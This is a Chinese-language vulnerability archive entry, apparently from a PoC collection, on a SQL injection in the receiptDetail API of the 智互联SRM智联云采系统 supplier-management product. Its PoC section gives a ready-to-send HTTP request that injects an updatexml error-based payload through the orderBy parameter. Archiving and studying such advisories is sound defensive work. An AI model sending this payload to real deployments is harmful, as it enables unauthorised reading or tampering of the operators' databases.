---
title: 智互联SRM智联云采系统 receiptDetail SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 智互联SRM智联云采系统
published: '2024-09-25'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/44a5f284-0032-4792-8aaa-b72de6d1e19d
biupoc_url: https://poc.biu.life/ti/OePkThbnmzMHq0i2VY9oyHknE2eS3BykAf-jRnsdMN_aoZpaxWkegDz8u2qrFLjpkcp4gfl7JIOx3LNinvodu3PvgsB7Bo0E18aNbMD9AZYHdROa2PLL
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FreceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3436436.html
- https://ddpoc.com/DVB-2024-8482.html
- https://cn-sec.com/archives/3414630.html
- https://blog.csdn.net/2303_77176437/article/details/143978513
---

# 智互联SRM智联云采系统 receiptDetail SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OePkThbnmzMHq0i2VY9oyHknE2eS3BykAf-jRnsdMN_aoZpaxWkegDz8u2qrFLjpkcp4gfl7JIOx3LNinvodu3PvgsB7Bo0E18aNbMD9AZYHdROa2PLL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：智互联SRM智联云采系统
- **收录日期**：2024-09-25
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /adpweb/api/srm/delivery/receiptDetail?orderBy=updatexml(1,concat_ws(0x7e,md5(10086)),1)&pageSize=1&pageNumber=1 HTTP/1.1
Host: 
Accept: application/x-shockwave-flash, image/gif, image/x-xbitmap, image/jpeg, image/pjpeg, application/vnd.ms-excel, application/vnd.ms-powerpoint, application/msword, */*
Accept-Encoding: identity
Accept-Language: zh-cn,zh;q=0.8,en-us;q=0.5,en;q=0.3
Connection: keep-alive
Dnt: 1
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
```

独立文件：[`pocs/2024/2024_智互联srm智联云采系统-receiptdetail-sql注入漏洞.http`](../../pocs/2024/2024_智互联srm智联云采系统-receiptdetail-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/44a5f284-0032-4792-8aaa-b72de6d1e19d
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FreceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3436436.html
- https://ddpoc.com/DVB-2024-8482.html
- https://cn-sec.com/archives/3414630.html
- https://blog.csdn.net/2303_77176437/article/details/143978513
